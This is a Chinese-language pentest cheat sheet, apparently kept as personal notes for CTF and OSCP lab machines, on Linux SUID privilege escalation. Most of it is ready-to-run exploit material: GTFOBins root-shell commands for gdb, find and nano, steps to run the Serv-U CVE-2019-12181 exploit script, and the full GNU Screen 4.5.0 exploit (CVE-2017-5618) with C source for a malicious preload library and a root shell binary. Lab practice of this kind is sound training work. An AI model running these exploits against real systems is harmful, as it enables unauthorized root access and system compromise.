# SUID 權限服務劫持 (suid)
本文件說明如何利用 SUID 權限進行本地特權提升，並以 Serv-U FTP Server 漏洞為例。

## 🔍 檢測本機 SUID 檔案
可以使用以下指令枚舉系統中所有具備 SUID 權限的二進位檔案：
```bash
find / -perm -u=s -type f 2>/dev/null
```

## 🔍 SUID 配合 GTFOBins 逃逸利用
GTFOBins 是一個精心策劃的 Unix 二進制檔案列表，這些檔案可用於繞過配置錯誤系統中的本地安全限制。
當某個系統二進位檔案被配置了不當的 `SUID` 權限（且擁有者為 `root`），普通使用者在執行它時會暫時獲得 root 特權。如果該二進位檔案包含執行指令或與環境互動的特質，即可利用 GTFOBins 的手段進行權限逃逸。

---

## 💥 gdb SUID 權限逃逸 (gdb)
若二進位檔案 `gdb` 被賦予了 `SUID` 權限，可以藉由其內建的 Python 支持環境直接執行特權的 Shell。常見利用命令如下：

### 1. 直接以特權模式啟動 Shell (更通用)
```bash
gdb -nx -ex 'python import os; os.execl("/bin/sh", "sh", "-p")' -ex quit
```

### 2. 提升 RUID 後呼叫內建 Shell (免 -p)
透過 Python 將 RUID 設定為 0 (root)，繞過子 Shell 啟動時的自動降權防禦，再利用 GDB 的 `!` 呼叫系統 shell：
```bash
gdb -nx -ex 'python import os; os.setuid(0)' -ex '!/bin/sh' -ex quit
```

### 3. 讀取敏感檔案 (免 Shell)
由於 GDB 以 root 權限執行內建 Python 環境，因此能直接讀取普通使用者無權限讀取的敏感檔案（如 flag 或系統設定檔）：
```bash
gdb -nx -ex 'python print(open("/path/to/file").read())' -ex quit
```

---

## 💥 Serv-U FTP Server 本地提權 (serv-u-ftp-server)
*   **CVE 編號**：CVE-2019-12181 (適用於 Serv-U FTP Server < 15.1.7)
*   **利用方法**：
    透過本機資訊枚舉（如 `linpeas`）發現具有 SUID 屬性的 `/usr/local/Serv-U`，使用對應的 Exploits 本地利用程式：
    ```bash
    # 賦予 Exploits 腳本執行權限並運行
    chmod +x 47173.sh
    ./47173.sh
    ```
    執行成功後，將會自動釋放一個 root SUID Shell 位於 `/tmp/sh`，執行它即可獲得 `root` 權限。

---

## 💥 GNU Screen 4.5.0 SUID 權限逃逸 (screen-4.5.0)
*   **CVE 編號**：CVE-2017-5618
*   **漏洞原理**：
    當 `screen-4.5.0` 二進位檔案被配置了 SUID 權限，其日誌紀錄功能 (-L) 允許建立或覆寫任意檔案。攻擊者可利用此特性將惡意共享庫 `/tmp/libhax.so` 的路徑寫入 `/etc/ld.so.preload`，當觸發 `screen` 執行時即會加載該共享庫，將 SUID 提權 Shell `/tmp/rootshell` 之擁有者變更為 root 並賦予 `04755` 權限。
*   **利用步驟**：
    1. 在 Kali 端編譯 `libhax.so` 與 `rootshell`：
       ```c
       // libhax.c
       #include <stdio.h>
       #include <sys/types.h>
       #include <unistd.h>
       #include <sys/stat.h>

       __attribute__ ((__constructor__))
       void dropshell(void){
           chown("/tmp/rootshell", 0, 0);
           chmod("/tmp/rootshell", 04755);
           unlink("/etc/ld.so.preload");
           printf("[+] SUID shell set on /tmp/rootshell!\n");
       }
       ```
       ```c
       // rootshell.c
       #include <stdio.h>
       #include <unistd.h>
       #include <sys/types.h>

       int main(void){
           setuid(0);
           setgid(0);
           seteuid(0);
           setegid(0);
           execl("/bin/sh", "sh", NULL);
           return 0;
       }
       ```
       ```bash
       gcc -fPIC -shared -ldl -o libhax.so libhax.c
       gcc -static -o rootshell rootshell.c
       ```
    2. 傳送至目標機 `/tmp/` 目錄並賦予執行權限：
       ```bash
       chmod +x /tmp/rootshell
       ```
    3. 寫入 `/etc/ld.so.preload` 並觸發 SUID 載入：
       ```bash
       cd /etc
       umask 000
       screen -D -m -L ld.so.preload echo -ne "\x0a/tmp/libhax.so"
       screen -ls
       /tmp/rootshell
       ```

---

## 💥 find / nano SUID 權限逃逸 (GTFOBins)
當 `/usr/bin/find` 或 `/usr/bin/nano` 被賦予 `SUID` 權限且擁有者為 `root` 時，可直接利用 GTFOBins 進行提權：
*   **`find` 執行特權 Shell**：
    ```bash
    find . -exec /bin/sh -p \; -quit
    ```
*   **`nano` 編輯系統檔案（如 `/etc/passwd`、`/etc/shadow`）**：
    使用 `nano /etc/passwd` 新增 UID 為 `0` 的高權限帳號後，再以 `su` 切換至該帳號取得 `root` 權限。

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[Election1]] (利用 SUID Serv-U FTP Server 溢出提權)
    *   [[Gaara]] (利用 SUID `gdb` 進行特權提升取得 root Shell)
    *   [[OSCP-A]] (利用 SUID `/usr/bin/screen-4.5.0` 搭配 `/etc/ld.so.preload` 覆寫取得 root 權限)
    *   [[Tre]] (透過可寫腳本 `/usr/bin/check-system` 為 `/usr/bin/find` 或 `/usr/bin/nano` 加上 SUID 權限後，利用 GTFOBins 取得 root 權限)
